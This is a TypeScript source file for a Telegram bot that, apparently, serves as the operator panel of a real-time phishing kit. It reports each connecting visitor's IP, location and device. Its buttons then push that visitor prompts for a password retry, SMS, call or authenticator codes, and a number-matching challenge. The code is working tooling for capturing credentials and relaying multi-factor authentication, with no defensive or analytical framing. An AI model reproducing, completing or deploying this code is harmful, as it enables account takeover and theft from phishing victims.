import { Telegraf, Context } from "telegraf";
import { Message } from "telegraf/types";
import dotenv from "dotenv";
import { db } from "../config/firebase";
import { DB_NAME } from "../config/config";

dotenv.config();

const BOT_TOKEN =
  process.env.NODE_ENV == "Development"
    ? process.env.TEST_BOT_TOKEN
    : process.env.BOT_TOKEN;

if (!BOT_TOKEN) {
  throw new Error("BOT_TOKEN is not defined in environment variable");
}

const bot = new Telegraf(BOT_TOKEN);

const adminChatId: number | null = parseInt(
  `${
    process.env.NODE_ENV == "Development"
      ? process.env.TEST_ADMIN_CHAT_ID
      : process.env.ADMIN_CHAT_ID
  }`,
);

// Bot commands
bot.command("start", (ctx: Context) => {
  console.log({ adminID: ctx.chat?.id });

  ctx.reply(
    "🤖 *Admin Bot Started*\n\n" +
      "You will receive notifications when users interact with the website.\n" +
      "Reply to any user message to send them a response.",
    { parse_mode: "Markdown" },
  );
});

bot.command("help", (ctx: Context) => {
  ctx.reply(
    "*Available Commands:*\n\n" +
      "/start - Initialize the bot\n" +
      "/help - Show this help message\n" +
      "/status - Check bot status\n\n" +
      "*How to use:*\n" +
      "• Reply to any message to respond to that user\n" +
      { parse_mode: "Markdown" },
  );
});

bot.command("status", (ctx: Context) => {
  const status = adminChatId ? "🟢 Active" : "🔴 Not initialized";
  ctx.reply(
    `*Bot Status:* ${status}\n` + `*Time:* ${new Date().toLocaleString()}`,
    { parse_mode: "Markdown" },
  );
});

bot.on("message", async (ctx: Context) => {
  try {
    const message = ctx.message as Message.TextMessage;
    if (ctx.chat?.id != adminChatId)
      ctx.reply("❌ You need authorization to use this bot.");
    if (message.reply_to_message && "text" in message.reply_to_message) {
      const originalMessage = message.reply_to_message.text;

      const userIdMatch = originalMessage.match(/👤 User: (.+)/);

      if (userIdMatch && userIdMatch[1]) {
        const userId = userIdMatch[1].trim();
        const adminReply = message.text.startsWith("/")
          ? message.text
          : `/message ${message.text}`;

        await db.collection(DB_NAME).doc(userId).collection("messages").add({
          message: adminReply,
          timestamp: new Date(),
        });
      } else {
        ctx.reply("⚠️ Could not identify user from the original message.");
      }
    }
  } catch (error) {
    console.error("Error handling admin reply:", error);
    ctx.reply("❌ Error sending reply. Please try again.");
  }
});

bot.on("callback_query", async (ctx) => {
  try {
    if (!("data" in ctx.callbackQuery)) {
      return;
    }
    const callbackData = ctx.callbackQuery.data;

    if (callbackData?.startsWith("reply_")) {
      const [_, userId, action] = callbackData.split("_");

      const messages: Record<string, string> = {
        yes: "/yes",
        password: "/password",
        sms: "/message Enter the verification code sent to you via SMS.",
        authenticator:
          "/message Open your authenticator app and enter the code.",
        authcode: "/authcode",
        call: "/message Enter the verification code you received via call.",
        number: "/number",
        success: `/success`,
      };

      const adminReply = messages[action];

      if (
        (adminReply && userId) ||
        ((action.startsWith("/code") || action.startsWith("/auth")) && userId)
      ) {
        if (
          adminReply == messages["number"] ||
          adminReply == messages["authcode"]
        ) {
          const numbers: number[][] = [];
          for (let i = 1; i < 101; i += 6) {
            const elements: number[] = [];
            for (let k = i; k < i + 6 && k < 101; k++) {
              elements.push(k);
            }

            numbers.push(elements);
          }
          const numberButtons = numbers.map((e) => [
            ...e.map((k) => {
              const value = {
                text: `${k}`,
                callback_data:
                  adminReply == messages["number"]
                    ? `reply_${userId}_/code${k}`
                    : `reply_${userId}_/auth${k}`,
              };
              return value;
            }),
          ]);
          await ctx.editMessageReplyMarkup({
            inline_keyboard: [...numberButtons],
          });
        } else {
          const codeAction =
            action.startsWith("/code") || action.startsWith("/auth");

          await db
            .collection(DB_NAME)
            .doc(userId)
            .collection("messages")
            .add({
              message: codeAction ? action : adminReply,
              timestamp: new Date(),
              read: false,
            });

          await ctx.answerCbQuery("💬 Sent to User");
        }
      }
    } else if (callbackData?.startsWith("custom_")) {
      await ctx.answerCbQuery(
        "💬 Reply to the original message with your custom response",
      );
    }
  } catch (error) {
    console.error("Error handling callback query:", error);
    await ctx.answerCbQuery("❌ Error processing request");
  }
});

const escapeHTML = (text: any): string =>
  String(text ?? "Unknown")
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;");
// Function to send user message to admin
export const sendToAdmin = async (userId: string, userMessage: string) => {
  if (!adminChatId) {
    console.error("❌ Admin chat ID not set. Admin must start the bot first.");
    return false;
  }

  try {
    const messageText =
      `📨 *New Message from User*\n\n` +
      `👤 User: ${escapeHTML(userId)}\n` +
      `💬 Message:\n${escapeHTML(userMessage)}`;

    await bot.telegram.sendMessage(adminChatId, messageText, {
      parse_mode: "Markdown",
      reply_markup: {
        inline_keyboard: [
          [
            {
              text: "✅ Yes Prompt",
              callback_data: `reply_${userId}_yes`,
            },
            {
              text: "❌ Password Error",
              callback_data: `reply_${userId}_password`,
            },
          ],
          [
            {
              text: "📝 SMS Code",
              callback_data: `reply_${userId}_sms`,
            },
            {
              text: "📝 Call Code",
              callback_data: `reply_${userId}_call`,
            },
          ],
          [
            {
              text: "📝 Number Prompt",
              callback_data: `reply_${userId}_number`,
            },
            {
              text: "📝 Authenticator Prompt",
              callback_data: `reply_${userId}_authcode`,
            },
          ],
          [
            {
              text: "📝 Authenticator Code",
              callback_data: `reply_${userId}_authenticator`,
            },
            {
              text: "✅ Success",
              callback_data: `reply_${userId}_success`,
            },
          ],
        ],
      },
    });

    return true;
  } catch (error) {
    console.error("Error sending message to admin:", error);
    return false;
  }
};

// Function to notify admin of new user connection

export const notifyNewUser = async (userId: string, deviceInfo: any) => {
  if (!adminChatId) {
    console.error("❌ Admin chat ID not set. Admin must start the bot first.");
    return false;
  }

  try {
    const messageText =
      `🔔 <b>New User Connected</b>\n\n` +
      `👤 User ID: ${escapeHTML(userId)}\n` +
      `🕐 Connected: ${escapeHTML(new Date().toLocaleString())}\n` +
      `🌍 Timezone: ${escapeHTML(deviceInfo.timezone)}\n` +
      `💻 Device: ${escapeHTML(deviceInfo.device)}\n` +
      `🖥️ Browser: ${escapeHTML(deviceInfo.browser)}\n` +
      `📱 OS: ${escapeHTML(deviceInfo.os)}\n` +
      `📱 IP: ${escapeHTML(deviceInfo.ip)}\n` +
      `📍 Location: ${escapeHTML(deviceInfo.location)}`;

    await bot.telegram.sendMessage(adminChatId, messageText, {
      parse_mode: "HTML",
      reply_markup: {
        inline_keyboard: [
          [
            {
              text: "✅ Yes Prompt",
              callback_data: `reply_${userId}_yes`,
            },
            {
              text: "❌ Password Error",
              callback_data: `reply_${userId}_password`,
            },
          ],
          [
            {
              text: "📝 SMS Code",
              callback_data: `reply_${userId}_sms`,
            },
            {
              text: "📝 Call Code",
              callback_data: `reply_${userId}_call`,
            },
          ],
          [
            {
              text: "📝 Number Prompt",
              callback_data: `reply_${userId}_number`,
            },
            {
              text: "📝 Authenticator Prompt",
              callback_data: `reply_${userId}_authcode`,
            },
          ],
          [
            {
              text: "📝 Authenticator Code",
              callback_data: `reply_${userId}_authenticator`,
            },
            {
              text: "✅ Success",
              callback_data: `reply_${userId}_success`,
            },
          ],
        ],
      },
    });

    return true;
  } catch (error) {
    console.error("Error notifying admin of new user:", error);
    return false;
  }
};

// Launch bot
export const startBot = async () => {
  try {
    await bot.launch();
    console.log("🤖 Admin Telegram bot started in polling mode");
  } catch (error) {
    console.error("❌ Error starting bot:", error);
  }

  // Enable graceful stop
  process.once("SIGINT", () => bot.stop("SIGINT"));
  process.once("SIGTERM", () => bot.stop("SIGTERM"));
};
export default bot;
